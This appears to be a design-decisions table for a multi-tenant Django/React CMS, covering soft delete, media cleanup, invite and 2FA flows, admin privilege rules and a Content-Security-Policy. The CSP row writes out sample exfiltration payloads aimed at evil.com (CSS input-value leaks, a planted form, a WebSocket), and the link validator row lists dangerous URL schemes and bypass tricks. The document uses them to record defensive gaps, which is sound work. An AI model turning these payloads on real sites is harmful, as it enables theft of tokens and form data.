| Stale signal — sibling propagation on source edit | Editing the source-locale `PageTranslation` or `ServiceTranslation` (i.e. `locale == workspace.default_locale`) with at least one translatable text field actually changed marks every sibling translation that is `translation_status='published'` as `'stale'`. Implementation: `pre_save` snapshots the persisted row to compute the text-field diff; `post_save` runs a single `queryset.update()` (no recursion — `.update()` skips signals). Tracked text fields: Page → `title, subtitle, description, short_description, meta_title, meta_description`; Service → `name, subtitle, description, short_description`. Saves on non-source rows, creates, and `translation_status`-only flips are inert. Block translations (`PageBlockTranslation`) deferred. Opt-out via `core.translation_signals.disable_stale_signal()` (ContextVar-based, used by data migrations and the auto-translate endpoint) |
| Lifecycle: archived vs soft-deleted | Two independent fields. Canonical `status='archived'` = retired indefinitely, hidden from public, no purge timer (intentional retirement). `deleted_at IS NOT NULL` = soft-deleted, hidden from default queries, hard-deleted by `purge_deleted` after N days. Soft-delete cascades from canonical (Page/Service/Product/Post) to translations and blocks atomically via `queryset.update(deleted_at=now)` (no Python loop). Restore reverses the cascade using `Model.all_objects` so it sees the deleted children. Models with SoftDeleteMixin: `Page`, `Service`, `Product`, `Post`, `PageTranslation`, `ServiceTranslation`, `ProductTranslation`, `PostTranslation`, `PageBlock`, `PageBlockTranslation`. Endpoints: `GET /<entity>/trash/`, `POST /<entity>/:id/restore/`, `GET /<entity>/:pk/translations/trash/`, `POST /<entity>/:pk/translations/:locale/restore/`, `DELETE /<entity>/:id/permanent/` (admin-only, returns 409 with structured `{error, details}` if blocking associations exist). Hard-delete blockers: pages → live child pages; services → future appointments (pending/confirmed). Management command `python manage.py purge_deleted [--days=30] [--page-days N] [--service-days N] [--product-days N] [--post-days N] [--translation-days N] [--block-days N] [--dry-run]`. Recommended cron: daily at 03:00 UTC |
| Unified delete semantics (ticket 86ca7w9va) | One rule decides hard vs soft: **authored content** (Page, Service, Product, Post + their translations, PageBlock + its translations) is SOFT-deleted and recoverable; **taxonomy** (the three categories + their translations) is HARD-deleted but guarded — `destroy` returns 409 `{code: "category_in_use", details: {count}}` while live children reference it (no more silent SET_NULL orphaning); **binary assets** (gallery images, product images) stay HARD (no trash for files) with a frontend confirmation dialog. `NestedTranslationViewSet` subclasses declare `delete_strategy = "soft" | "hard"` explicitly (the old `hasattr(instance, "soft_delete")` polymorphism silently produced different outcomes per resource and let `PageBlockTranslationViewSet` hard-delete a soft-capable model). Soft translation models replaced `unique_together` with **conditional `UniqueConstraint`s** (`condition=Q(deleted_at__isnull=True)`) so a soft-deleted row never blocks recreating the same `(parent, locale)` or `(workspace, locale, slug)` — i.e. the slug is *released* on delete (previously delete→recreate raised IntegrityError 500; latent only because no delete UI existed). Because `unique_together` removal also dropped DRF's auto `UniqueTogetherValidator`, `NestedTranslationViewSet._check_update_collisions` re-checks live-row collisions on update for the field-level 400. Restore is conflict-aware everywhere (`api/lifecycle.py` helpers): restoring an entity/translation whose slug was reused by a live row → 409 `{code: "slug_conflict", conflicts: [{locale, slug, held_by}]}`; retrying with `override: true` (strictly-typed flag — string `"false"` is not truthy) re-slugs the RESTORED row (`home` → `home-2`) — the live row's URL is never touched. Single-translation restore where the locale was recreated → 409 `locale_conflict`, no override (locales can't be suffixed). The re-slug happens while the row is still soft-deleted, then `deleted_at` flips inside `transaction.atomic()` (suffixes roll back if the flip fails; a concurrent create racing past the checks surfaces as a clean 409 via IntegrityError mapping). Cascade soft-delete only touches LIVE children and cascade restore is **timestamp-matched** (`deleted_at == parent.deleted_at`): individually trashed translations are neither overwritten nor resurrected by a parent delete→restore cycle, and two trashed rows of the same (parent, locale) can never flip live together. Translation restore picks the NEWEST trashed version (`order_by('-deleted_at')`) and requires admin (restore mirrors delete authority across all viewsets). Frontend: `apiFetch` errors preserve the unflattened JSON under `err.body` because `flattenDrfErrors` joins arrays of objects into strings — structured payloads (`conflicts`) are read via `lib/lifecycle.ts:getSlugConflicts`. Frontend: delete-translation button (admin, non-default locale) + per-editor "Deleted translations" / "Deleted blocks" trash sections with restore + conflict override dialog (`components/translations/TranslationTrashSection.tsx`, `lib/lifecycle.ts`); gallery image delete now confirms. Products/Blog got the backend lifecycle now, their delete/restore UI ships with their FE |
| Media file lifecycle — delete-on-commit signals + orphan janitor (ticket 86ca8a8rk) | A file in MEDIA_ROOT lives exactly as long as some DB row references it. `core/files.py` registers, per (model, field) in `MEDIA_CLEANUP_REGISTRY` (`PageBlock.image`, `PageBlockGalleryImage.image`, `ProductImage.image`, `Service.hero_image`, `TenantProfile.logo`): `post_delete` → `transaction.on_commit(storage.delete)` (file dies only when the row's deletion COMMITS; rollback leaves it untouched — a live row can never point to a dead file; cascading hard deletes and `purge_deleted` fire per-child signals, and registering receivers disables Django's fast-delete for these models), plus a `pre_save`/`post_save` split for replacements: `pre_save` compares stored-vs-incoming names and stashes the old one (clearing any stale stash from a failed earlier save first), `post_save` schedules the deletion — scheduling from post_save (never pre_save) is what keeps autocommit safe, because this project has no ATOMIC_REQUESTS and `on_commit` runs callbacks IMMEDIATELY outside an atomic block, so a pre_save schedule would unlink the old file before the UPDATE even executes. Covers image replacement, `clear_image` and logo clears; `update_fields` saves that don't touch the file fields skip entirely (soft_delete stays free) and inserts are skipped via `_state.adding` (UUID-default PKs are never None). Eager deletion is safe because uploads use unique UUID names (`hashed_*_upload`) — rows never share files. Callbacks are best-effort (log, never raise). Completeness guarantee: `python manage.py purge_orphan_media [--dry-run] [--min-age-hours N=24] [--force]` scans only the five known prefixes against `all_objects` references (a SOFT-DELETED row still owns its files — they must survive for restore) and skips files newer than min-age (mtime) so in-flight uploads are never swept; `0` is refused unless `--force` is also passed, negative values raise `CommandError`, and per-file OS errors are counted/reported without aborting the sweep. Covers the pre-signal historical backlog, post-commit storage failures, and commit/callback crashes. Recommended cron: weekly (Sunday 04:00 UTC), alongside the daily `purge_deleted`. Local-filesystem walk today; an S3/GCS move requires switching the scan to `storage.listdir` (noted in the command docstring) |
| Configurable Django admin URL (`DJANGO_ADMIN_URL`) | Defense-in-depth on top of django-axes. `config/urls.py` reads `settings.DJANGO_ADMIN_URL` (env var, default `admin/`) instead of hardcoding the slug, so production can move the admin off the predictable path. `LOGOUT_REDIRECT_URL` (used by django-hijack release) is derived from the same setting so the post-release redirect always lands on the configured admin's user list. Trailing slash required. Reasoning: cuts noise from automated bot/scanner traffic and brute-force attempts; not a substitute for strong auth, just an additional layer |
| Team management — dual-scope endpoints (workspace vs platform) | `team/` app exposes 10 endpoints: `GET /api/team/members/?workspace=<id>` (workspace-scoped) or no param (tenant-wide), `PATCH /api/team/members/<id>/`, `DELETE /api/team/members/<id>/delete/?workspace=<id>` (workspace removal) or no param (tenant removal — drops every membership in tenant), `GET/POST /api/team/invites/`, `DELETE /api/team/invites/<id>/`, `POST /api/team/invites/<id>/resend/`, `POST /api/team/accept-invite/` (public), `POST /api/team/invite-continuation/` (public — token→continuation exchange), `POST /api/team/pending-invite/2fa-setup/` (public — deferred-creation 2FA QR), `POST /api/team/pending-invite/2fa-confirm/` (public — deferred-creation 2FA finalize). Defense-in-depth: every endpoint independently re-checks permissions via `team.permissions.{admin_workspace_ids, can_view_workspace_team, can_view_platform_team, can_promote_to_tenant_owner}`. Workspace admins (`role='admin'` in any workspace) can mutate only their admin-scoped workspaces; tenant owners (`is_tenant_owner=True`) any workspace in their tenant + can promote/demote owner; staff (`is_staff=True`) any tenant. Member PATCH uses a per-workspace desired-state reconcile (not add/remove sets) so role changes within the same workspace work correctly; the response is filtered to the caller's admin scope so an admin of W1 cannot see the target's memberships in W2/W3. Empty PATCH returns 400 (no covert read channel). Last-tenant-owner guard prevents demoting the only owner of a tenant. UI is the convenience layer, never the security boundary |
| Continuation flow — invite token never sits in /login URL | When the SPA's `accept-invite` POST returns 401 `requires_login` (existing-account path), the SPA exchanges the raw invite token for a one-shot opaque `continuation_id` via `POST /api/team/invite-continuation/` BEFORE redirecting to `/login?next=/accept-invite?continuation=<id>`. The continuation lives in the Django cache (10min TTL, single-use, atomic claim via `cache.add` sentinel). `accept_invite` accepts either `token` or `continuation`. Result: the raw 256-bit invite token never appears in browser history, Referer headers, or proxy access logs of the login page; only the opaque id does, and it's immediately consumed on accept |
| Deferred-creation 2FA flow — anti-preemption under tenant.require_2fa | When the invitee is a NEW account AND `tenant.require_2fa=True`, `accept_invite` does NOT create the User and does NOT consume the invite. Instead, the pending payload `{invite_id, email, password (Fernet-encrypted with SECRET_KEY-derived key), first_name, last_name, totp_secret, totp_fails}` is stashed in cache keyed by a 256-bit `setup_token` (30min TTL). The SPA drives `POST /api/team/pending-invite/2fa-setup/` (generates TOTP secret, returns otpauth URI for QR) and `POST /api/team/pending-invite/2fa-confirm/` (verifies TOTP). Confirm atomically creates User + confirmed `TOTPDevice` + recovery codes + workspace memberships + marks invite accepted, all under `transaction.atomic()` + `select_for_update()` on the Invite row, then logs in. If the invitee walks away mid-flow the cache TTLs out and the invite stays redeemable — closing the account-preemption gap where a stolen token would otherwise let an attacker lock in the email + their chosen password before TOTP is configured. Per-setup_token brute-force defense: 5 wrong codes invalidate the slot; 4 separate throttle scopes (10/min for accept/continuation/setup, 5/min for confirm) keep brute-force attempts capped while not letting one endpoint's traffic starve the others on a corporate NAT. `_verify_totp_code` does length+digit checks before the TOTP math so timing differences between non-numeric / wrong-length / wrong-but-valid codes are eliminated. Password is wrapped with Fernet (key = `SHA-256(SECRET_KEY)`) before caching so heap dumps / Sentry local-var captures / Redis snapshots without `SECRET_KEY` see opaque ciphertext |
| Invite tokens — 7-day TTL, rotation on resend, race-safe accept | `Invite` model: `token = secrets.token_urlsafe(32)` (URL-safe, 256-bit), `expires_at = now + 7d` set on create, status state machine (`pending → accepted | revoked | expired`). `UniqueConstraint(tenant, email)` is filtered to `status='pending'` so the same email can be re-invited after revoke. Resend rotates the token (old links die instantly) and bumps `expires_at`. Accept is wrapped in `transaction.atomic()` + `Invite.objects.select_for_update()` on the token row: parallel POSTs against the same token serialize, the second one sees `status != "pending"` and 400s. **Existing accounts can NOT auto-login on accept** — the caller must already be authenticated as the invited user (401 `requires_login` otherwise; 403 `wrong_user` if a different user is logged in). New accounts pass `password` which is validated against `AUTH_PASSWORD_VALIDATORS`. Email `EmailAddress` is marked verified=True on accept (delivery IS the verification). Multi-tenant guard: an existing user already in a different tenant gets HTTP 409. Tenant 2FA enforcement: if `tenant.require_2fa` is true and the invitee has no TOTP device, accept returns `{requires_2fa_setup, setup_token}` instead of completing the login — frontend renders `<Setup2FAModal>` with `setupToken` prop, exact same path as forced login enrollment. Public endpoint is rate-limited via `AcceptInviteThrottle` (10/min/IP scope=`accept_invite`). Audit: `audit.log_invite_*` on every mutation |
| Team mutation gates — race-safe + read-channel-proof | `member_patch` and `member_delete` enter via `_has_team_authority(caller)` — staff, tenant owner, or workspace admin somewhere — *before* any DB read, so a plain editor/viewer in the same tenant cannot use an empty PATCH as a covert read channel for member metadata. Both endpoints are wrapped in `transaction.atomic()` with `select_for_update()` on the target user row + the remaining-owners query for last-owner checks; this serializes parallel demotions/removals so the second one fails the gate cleanly. `_send_invite_email` is rendered under `translation.override(LANGUAGE_CODE)` so the email locale is never inferred from the inviting admin's session |
| `/team` page — dual-tab UI (Workspace + Platform) | Mirrors `/settings` two-tab pattern. Workspace tab visible to anyone with admin in any workspace of their tenant + tenant owners + staff (`canViewWorkspaceTeam`); Platform tab visible only to tenant owners + staff (`canViewPlatformTeam`). Sidebar nav entry filtered by `canManageTeam(user, workspace.tenant)`. Public `/accept-invite?token=<token>` route handles new-user signup (collects password) and existing-user link-up (just clicks Accept). On 2FA-required tenant, accept response returns 202 with `setup_token`; AcceptInvitePage swaps to `<Setup2FAModal>` and finalizes login on completion. Backend rejects every request that the UI shouldn't allow — no backend trusts the frontend's tab visibility |
| Gallery block — dedicated image model + per-locale alt/caption | `PageBlockGalleryImage` (FK to `PageBlock`, `image` ImageField OR `external_url`, `order`, `is_cover`) replaces the previous URL-list-in-JSON for `gallery` blocks. Per-locale alt/caption live in sibling `PageBlockGalleryImageTranslation` (matches Option B used everywhere else). Nested REST endpoints: `pages/:page/blocks/:block/gallery-images/` (multipart upload + bulk `reorder/` action) and `.../gallery-images/:id/translations/:locale/`. Server enforces the gallery-only constraint (400 on non-gallery blocks) and a single-cover invariant (setting `is_cover=true` demotes other rows atomically). Image and `external_url` are mutually exclusive on a row. Public renderer (`_build_blocks_payload`) materializes `content.images` as `[{url, external_url, alt, caption, is_cover, order}]` per request locale with fallback to workspace default. Data migration (`pages/0008_migrate_gallery_urls`) is idempotent and converts legacy `PageBlockTranslation.content.images` lists into rows; entries hosted under MEDIA_URL map to the file, the rest become `external_url`. `_obj_workspace` in `core/permissions.py` walks `gallery_image → block → page → workspace` for nested permission checks. Editor UX (`GalleryImagesEditor`) is row-per-image: file input + Upload button, alt/caption inline (saved on blur), star toggle for cover, ↑↓ reorder, delete; "+ Add image" appends a draft row. For NEW gallery blocks the editor is hidden until the block is saved once (no orphan-image edge case to handle) |
| `/media` served in dev | `config/urls.py` appends `static(MEDIA_URL, document_root=MEDIA_ROOT)` when `settings.DEBUG`. `vite.config.ts` proxies `/media` to the backend container alongside `/api`. Without this combination the SPA dev server returned its index.html for any `/media/...` URL, silently breaking `<img>` previews for hero, image, and gallery blocks |
| Link URL scheme allowlist (`_validate_safe_link`) | Per-image `link_url` and per-block CTA `cta_url` are CharFields (need to support root-relative paths and not just `URLField` schemes). `pages.models._validate_safe_link` rejects `javascript:`, `data:`, `vbscript:`, `file:`, protocol-relative (`//host`), WHATWG backslash equivalent (`/\host`), and embedded ASCII tab/CR/LF — browsers strip the last three during URL parsing per the WHATWG spec, so `/<TAB>\host` collapses to `/\host` and navigates off-origin. Allowlist: root-relative paths starting with a single `/`, plus schemes `http`, `https`, `mailto`, `tel`. Defense in depth: applied at model field validator + serializer field validator + frontend `sanitizeLinkUrl` (mirrors the BE rules) |
| File upload size cap (`CappedImageField`) | `api/fields.py` defines a DRF `ImageField` subclass that enforces a 10 MB cap and a single-file constraint BEFORE delegating to Pillow's image-open. Django's `FILE_UPLOAD_MAX_MEMORY_SIZE` is only the in-memory/spool threshold, not a hard cap — without an early size check Django writes a multi-GB upload to disk before validation rejects. Multi-file guard rejects requests sending several files under the same field name (avoids the 20× I/O amplification with `DATA_UPLOAD_MAX_NUMBER_FILES=20`). Applied to PageBlock.image, PageBlockGalleryImage.image, ProductImage.image, Service.hero_image. Settings: `DATA_UPLOAD_MAX_MEMORY_SIZE=10MB`, `FILE_UPLOAD_MAX_MEMORY_SIZE=10MB`, `DATA_UPLOAD_MAX_NUMBER_FILES=20`. Plus Pillow `MAX_IMAGE_PIXELS=24M` set in `PagesConfig.ready()` for decompression-bomb defense |
| Hashed `upload_to` callables | Every ImageField in the project (`PageBlock.image`, `PageBlockGalleryImage.image`, `ProductImage.image`, `Service.hero_image`, `TenantProfile.logo`) uses a top-level callable (`hashed_<x>_upload`) that stores files under a random UUID hex name. Defeats `/media` URL enumeration even when the directory is served unauthenticated (dev), and prevents cross-tenant collisions on identical original filenames. Callables are top-level (not closures) for Django migration serializability |
| `@action` permission eclipsing fix (`_enforce_editor_on_object`) | `TenantPermissionMixin.get_permissions()` routes unknown actions to `[IsTenantViewer()]` and ignores the `@action(permission_classes=[...])` decorator. The result: `translate`, `reorder`, `clear_image` and similar custom actions used to run under viewer-level permission even though the decorator declared `IsTenantEditor`. The helper `api.viewsets._enforce_editor_on_object(request, view, obj)` re-checks `IsTenantEditor` at both `has_permission` and `has_object_permission` levels (the latter walks `_obj_workspace(obj)` for cross-workspace authz). Applied to every `translate` action on Product/Page/PageBlock/Post/ServiceCategory/Service plus `reorder` and `clear_image`. Without it, a workspace editor in tenant T could trigger DeepL translations / reorders / image clears on rows in workspaces where they only had viewer membership |
| Frontend `useDraftField` hook | `frontend/src/hooks/useDraftField.ts` holds a single controlled input's draft locally so each keystroke doesn't re-render the rest of the tree. Syncs from the upstream `value` only when the input is NOT focused (otherwise an optimistic rollback could clobber the user's typing). Commits to `onCommit(draft)` on blur, plus a cleanup `useEffect` that commits on unmount if the field was focused and the draft differs — closes the "typed then nav-away" data-loss gap. Uses the "adjust state during render" pattern (`if (value !== lastSyncedValue) setLastSyncedValue(value)`) instead of an effect to keep the `react-hooks/set-state-in-effect` lint rule happy. Consumed by gallery alt/caption inputs and LinkPicker URL/label inputs |
| Multi-tenant memberships (ticket 86c9qg28d) | Replaced `User.tenant` FK + `User.is_tenant_owner` boolean + `User.branch` FK with a sibling `tenants.TenantMembership(user, tenant, is_owner, branch)` model that mirrors the existing `WorkspaceMembership` pattern. Rationale: lets a single human hold accounts in multiple tenants without forcing email aliases or duplicate User rows, eliminates the redundancy of encoding `User.tenant` *and* `WorkspaceMembership.workspace.tenant`, and matches the segment standard (GitHub, Linear, Notion, Vercel — single User + memberships). Implementation: `TenantMiddleware` resolves `request.tenant` from `user.active_workspace.tenant` with a fallback to the user's single `TenantMembership`. `User.email` stays globally unique — login is unchanged; the SPA tenant switcher (separate ticket) is the UX seam. The `accept-invite` 409 cross-tenant block was lifted: an existing user accepting an invite from a second tenant gets a new `TenantMembership` row. Last-owner-of-tenant guards moved from `User.is_tenant_owner` to `TenantMembership.is_owner`, plus a `Tenant`-row `select_for_update` serializes concurrent ownership mutations. Backwards-compatible read-only properties on `User` (`tenant`, `tenant_id`, `is_tenant_owner`) keep existing call sites green; the legacy `tenant=` / `is_tenant_owner=` / `branch=` kwargs on `User.objects.create_user` are absorbed by a shim in `UserManager._create_user` that materializes a `TenantMembership`. Why A (membership) and not B (full User split into auth + TenantMember): the two B-only use cases (service accounts, per-tenant display identity) had no current product requirement; A → B is incremental if ever needed (move display fields onto the membership one at a time), current → B was a 2–3 week big-bang refactor with permanent maintenance overhead. The `/me` response gained an additive `tenants[]` field (`[{id, name, slug, public_id, is_owner}, …]`) to unblock the future tenant switcher UI without changing the existing payload shape |
| Content-Security-Policy via `<meta>` (stopgap) | `frontend/index.html` carries a baseline CSP via `<meta http-equiv>` as XSS defense-in-depth. Motivation: pass v8 of the gallery PR adversarial review caught a real stored XSS regression where editor-controlled fields landed unescaped in a `<script type="application/ld+json">` body via `dangerouslySetInnerHTML` (commit `d067391` fixed the specific sink). The meta is the wider net for future sinks: `default-src 'self'`, `script-src 'self'` (no inline scripts — ld+json is data, not executed), `base-uri 'self'` (forbids `<base href="...">` rebasing, which would otherwise let an HTML-injection sink bypass `script-src 'self'`), `object-src 'none'` (legacy Flash/embed vectors), `style-src 'self' https://fonts.googleapis.com 'unsafe-inline'` (Tailwind 4 / shadcn / Radix inject inline styles for transitions and dynamic positioning — `'unsafe-inline'` is the residual weakness, mitigation requires nonces which `<meta>` can't deliver), `font-src 'self' https://fonts.gstatic.com` (Inter), `img-src 'self' data: blob: https:` (gallery `external_url` accepts arbitrary HTTPS images, plus `blob:` for file-picker previews — any HTTPS host means editors can plant tracking pixels, acceptable for trusted-editor threat model), `connect-src 'self' ws: wss:` (Vite HMR in dev; the broad `ws:`/`wss:` is intentional until Cloudflare narrows). `form-action` is intentionally OMITTED: `HijackBanner` POSTs `/hijack/release/` cross-origin in dev (`VITE_BACKEND_URL=http://localhost:8000` vs `localhost:5173`); Cloudflare task lands the directive with the actual prod hostname. Known gaps the meta CAN'T cover (each tracked at the Cloudflare task `86c9vwgbh`; CSS-exfil has its own ticket `86c9wth66`): `frame-ancestors` (browsers ignore it from meta — interim mitigation: `vite.config.ts` ships `X-Frame-Options: DENY` via BOTH `server.headers` AND `preview.headers` so neither `pnpm dev` nor `pnpm preview` exposes `/login` as iframe-embeddable; the prod static host needs the equivalent until the Cloudflare Transform Rule lands the proper `frame-ancestors 'none'`); `report-to` / `report-uri` (no violation reporting); no coverage of Django admin HTML pages nor allauth-rendered pages (`/accounts/password/reset/<key>/`, login templates). Pre-existing **active gaps** that the meta does NOT block (calibration against a "scripts blocked = safe" misread): **CSS-based input exfil** — `style-src 'unsafe-inline'` + `img-src https:` together let an injection sink read `<input value="...">` char-by-char via `<style>input[value^="a"]{background:url(https://evil.com/?c=a)}...` without executing JS (affects CSRF tokens in hidden inputs, OTP codes mid-entry, invite tokens if rendered as inputs — auto-filled passwords are SAFE because autofill writes to the live `.value` property, not the HTML attribute); **form-action exfil** — directive intentionally OMITTED to keep HijackBanner's cross-origin POST working, so injection sinks can plant `<form action="https://evil.com">` and harvest form data on user submit; **`connect-src ws:/wss:` schemes ship in prod** too (same `index.html` is the `vite build` source) — a prod XSS could open `new WebSocket("wss://evil.com")` for C2 / streaming exfil. The Cloudflare task closes the last two by tightening directives; the CSS-exfil ticket `86c9wth66` is the dedicated investigation for nonces and/or proxying editor `external_url`. **`/media/` MIME enforcement** is load-bearing for `script-src 'self'`: backend `CappedImageField` (`backend/api/fields.py`) routes uploads through Pillow's `Image.open()` so non-image uploads fail at the API boundary, BUT the prod static host serving `/media/` must also send `X-Content-Type-Options: nosniff` so browsers don't sniff polyglot uploads back to JS (Cloudflare task bundle). Dev caveat: Vite injects `@react-refresh` + `@vite/client` `<script>` blocks BEFORE the CSP `<meta http-equiv>` in `index.html`, so those run unrestricted in dev (HTML spec §4.2.5.3 — CSP via meta only applies to elements parsed AFTER the meta itself). The prod `vite build` output doesn't pre-inject anything, so the policy is fully active there. The follow-up Cloudflare Transform Rule (ClickUp task `86c9vwgbh`) moves the policy to an HTTP response header that covers all those gaps and also lets us tighten `connect-src` to the exact prod hostname; the `<meta>` is removed as part of that migration |
| Component root identifiers (`cmp-` prefix, ticket 123nx3khb7j) | Every frontend component (outside `src/components/ui/`) renders `cmp-<kebab-case-name>` as the FIRST class of the first DOM element it renders (`WorkspaceRail` → `cmp-workspace-rail`), so DevTools users can map a DOM node back to its component — search `cmp-` in the Elements panel to list them. Portal-based roots (`Dialog`, `Sheet`, `Popover`, `DropdownMenu`) carry it on their `*Content`; fragments on the first DOM child; early returns (loading/error/empty) repeat the same class; non-DOM components (`Navigate`, `Outlet`, providers) are skipped. Identifier only: never styled, never used as a test or JS selector. The `cmp-` prefix guarantees no collision with Tailwind utilities. Enforced by convention (frontend guide), not by lint — a custom ESLint rule resolving roots through fragments/portals/early returns was judged too brittle |
| Django admin user management (ticket 123nx3khtwx) | `UserAdmin` uses project forms keyed on email (`accounts/forms.py`: `UserAdminCreationForm`, `UserAdminChangeForm`). Emails are NFKC-folded, stripped, lowercased and must be ASCII (`accounts/emails.normalize_email`); duplicates are rejected against `User.email` AND other users' verified allauth `EmailAddress` rows (`email_in_use`), with a DB backstop `UniqueConstraint(Lower("email"))`. Any admin write that sets an email calls `sync_primary_email_address` so the user has exactly one verified+primary `EmailAddress` — the same end state as `accept_invite` / email-change confirm; without it allauth's `SOCIALACCOUNT_EMAIL_AUTHENTICATION_AUTO_CONNECT` wipes the password on the first Google login. After inlines save, `active_workspace` is set to `User.default_workspace()` when left empty on create, and reassigned (or cleared if nothing is reachable) with a warning when the chosen one is unreachable (not staff, no `WorkspaceMembership`, not tenant owner). One audit row per admin save. Admin creates/updates/deletes of User, TenantMembership and WorkspaceMembership (incl. cascades, bulk delete, password page) write `core.AuditLog` with `metadata.source="admin"` and field names only (never values); an admin email change also records `email_change: {from, to}` and, after commit, emails a notice to the previous address (without disclosing the new one). Privilege boundary: see "Staff vs superuser". `User.default_workspace()` (WorkspaceMembership first, else a workspace of an owned tenant) is the single rule for landing a user: used by `/api/auth/me/` and by the admin after inlines save, so owners without a WorkspaceMembership don't hit 403s |
| SPA links from the backend (`core.frontend.frontend_url`) | Every emailed/redirect link to the SPA (password reset, email confirmation, invites, allauth adapter redirects) is built with `frontend_url(path)`, which keeps any path prefix in `FRONTEND_URL` (`urljoin` drops it). System check `core.E001` rejects a non-absolute `FRONTEND_URL`; deploy check `core.E002` (`manage.py check --deploy`) errors when it isn't https, since those links carry single-use tokens; deploy check `core.W002` warns when `DRF_NUM_PROXIES` and `TRUST_X_FORWARDED_FOR` disagree. Token-bearing URLs are never logged (the email-confirmation URL is logged only when `DEBUG`). `POST /api/auth/forgot-password/` sends mail via `core.mail.send_mail_quietly` (bounded background pool, `EMAIL_TIMEOUT`, failures logged, never raised; synchronous with the in-memory test backend), so status and timing don't reveal whether an account exists; it is throttled per client IP, and at most 3 mails per inbox per 5 minutes are sent — past that it still answers 200 and skips sending, so nobody can lock a victim out of resetting. DRF `NUM_PROXIES` (`DRF_NUM_PROXIES`, default 0) decides whether `X-Forwarded-For` is trusted for throttling. The SPA can be served under a path prefix: `FRONTEND_URL` path = frontend `VITE_BASE_PATH` (Vite `base` + router `basename` without trailing slash, so the bare `/app` matches); backend routes (`/api`, `/media`, `/accounts/google/login/`, `/hijack/`) stay at the origin root; paths stored in content (block links `/p/...`) never carry the SPA base (portable; also used by the customer's site) and the SPA adds it only when rendering a raw link via `spaHref` / `spaAbsoluteUrl` (`frontend/src/lib/spaUrl.ts`) — `<Link>` / `navigate()` rely on the router `basename`; `CSRF_TRUSTED_ORIGINS` defaults to the origin of `FRONTEND_URL` |
| **Staff vs superuser** (ticket 123nx3khtwx) | **Criterion: identity (email, password) and ownership (who is a tenant owner) are reserved for superusers; everything operational stays available to staff.** In the app/API both `is_staff` and `is_superuser` get platform god-mode (all tenants' content, hijack of non-staff users). **Reserved for superusers:** changing an existing user's email or password in the admin; *granting* identity records in third-party admins (allauth `EmailAddress`/`EmailConfirmation`/`SocialAccount`/`SocialToken`, django-otp `TOTPDevice`/`StaticDevice` — add/change only, via `SuperuserOnlyGrantMixin`) and editing `SocialApp`/`Group`/`Permission` (`SuperuserOnlyWriteMixin`); creating/editing `TenantMembership` and deleting owner rows; promoting/demoting/inviting/re-sending/removing tenant owners in `/api/team/` (`can_promote_to_tenant_owner`); editing `is_staff`/`is_superuser`/groups/permissions; changing or deleting other staff/superuser accounts; deactivating an owner. **Staff keep:** all SPA content, hijack, viewing users, editing names/username, workspace roles (`WorkspaceMembership`), *revoking* identity records (delete an EmailAddress/SocialAccount/2FA device = e.g. reset 2FA), deleting non-owner users (their non-owner memberships cascade), revoking any invite (revoking grants nothing), creating users — **without a password and with an unverified email** (`StaffUserCreationForm`); the person activates the account with "Forgot password", and a successful reset verifies the address. **Hijack is support-only:** from an impersonated session, change password, email change, 2FA setup/confirm/disable/regenerate, tenant 2FA policy and every owner change return `403 {"code": "hijacked_session"}` (`core.hijack`). Staff can't delete or deactivate themselves. Rationale: a verified email (trusted by Google SSO auto-connect), a known password or an attached Google account are each a permanent account takeover, unlike an audited, read-mostly impersonation. Revoking is blocked for plain staff when the record belongs to another staff/superuser (no stripping a superuser's 2FA). The team API applies the same protection: plain staff and tenant admins can't change roles/memberships of staff/superuser accounts (`403 protected_account`). Third-party identity admins and the standalone membership admins write `core.AuditLog` (`AdminAuditMixin`). An admin email change also deletes the user's Google links (`SocialAccount`) and ends all their sessions (audited as `revoked`). The standalone membership admins apply the same platform-account protection (`ProtectPlatformAccountsMixin`), and team members carry `is_protected` so the SPA hides Edit/Remove on them; the API returns the same-tenant 404 before `protected_account` (no enumeration). Session revocation endpoints are blocked while impersonating. `/api/auth/me/` exposes `is_superuser` and `is_hijacked`; the SPA hides owner controls from plain staff and during impersonation, hides email/password/2FA on the profile while impersonating, and localizes `hijacked_session` / `owner_remove_forbidden` / `protected_account` |
| **Authentication surface: SPA only** (ticket 123nx3khtwx) | allauth's HTML account UI is **not** mounted: `config/urls.py` includes `accounts.allauth_urls`, which exposes only Google OAuth (`/accounts/google/login/` + callback) and turns the URL names allauth may reverse (`account_login`, `account_signup`, `account_inactive`, `socialaccount_login_*`, `socialaccount_signup`) into redirects to the SPA `/login?error=…`. Rationale: `/accounts/login/` logged users in without the 2FA gate, `/accounts/signup/` allowed public signup, and `/accounts/email/`, `/password/set/`, `/3rdparty/` let an impersonated session add emails, set passwords or connect Google accounts. Self-signup is closed (`BotlyaAccountAdapter.is_open_for_signup` → False; invite-only). Django admin: `OTP_ADMIN_HIDE_SENSITIVE_DATA = True` (no TOTP keys / backup codes rendered) and, with `ADMIN_REQUIRE_2FA` (default: on when `DEBUG` is off), the admin site becomes django-otp's `OTPAdminSite` (`core.admin_site.configure_admin_site`, `OTPMiddleware`) — admin login requires a confirmed TOTP device, enrolled from the SPA profile. Google OAuth itself is login-only: `BotlyaSocialAccountAdapter.pre_social_login` refuses `process=connect` (attaching a Google account to the current session = identity change) and any social flow from an impersonated session; the target user is the already-linked one when the SocialAccount exists (else the email owner), and the 2FA gate runs on that user; missing/unknown email → `/login?error=not_invited`; `on_authentication_error` sends every OAuth failure to `/login?error=social_cancelled|social_error` (never allauth's HTML error page). Platform staff: with `STAFF_REQUIRE_2FA` (default = `ADMIN_REQUIRE_2FA`) staff must enroll 2FA at SPA login, and `HIJACK_PERMISSION_CHECK = core.hijack.can_hijack` allows impersonation only to staff with a confirmed TOTP device. drf-spectacular schema/docs are `IsAdminUser` outside `DEBUG`. Throttles and the reset-mail cap use `CACHES` (`CACHE_URL`, default LocMem = per process; use Redis or the DB cache in production); django-axes IP resolution follows the same proxy settings (`AXES_IPWARE_*` derived from `DRF_NUM_PROXIES` / `TRUST_X_FORWARDED_FOR`) |
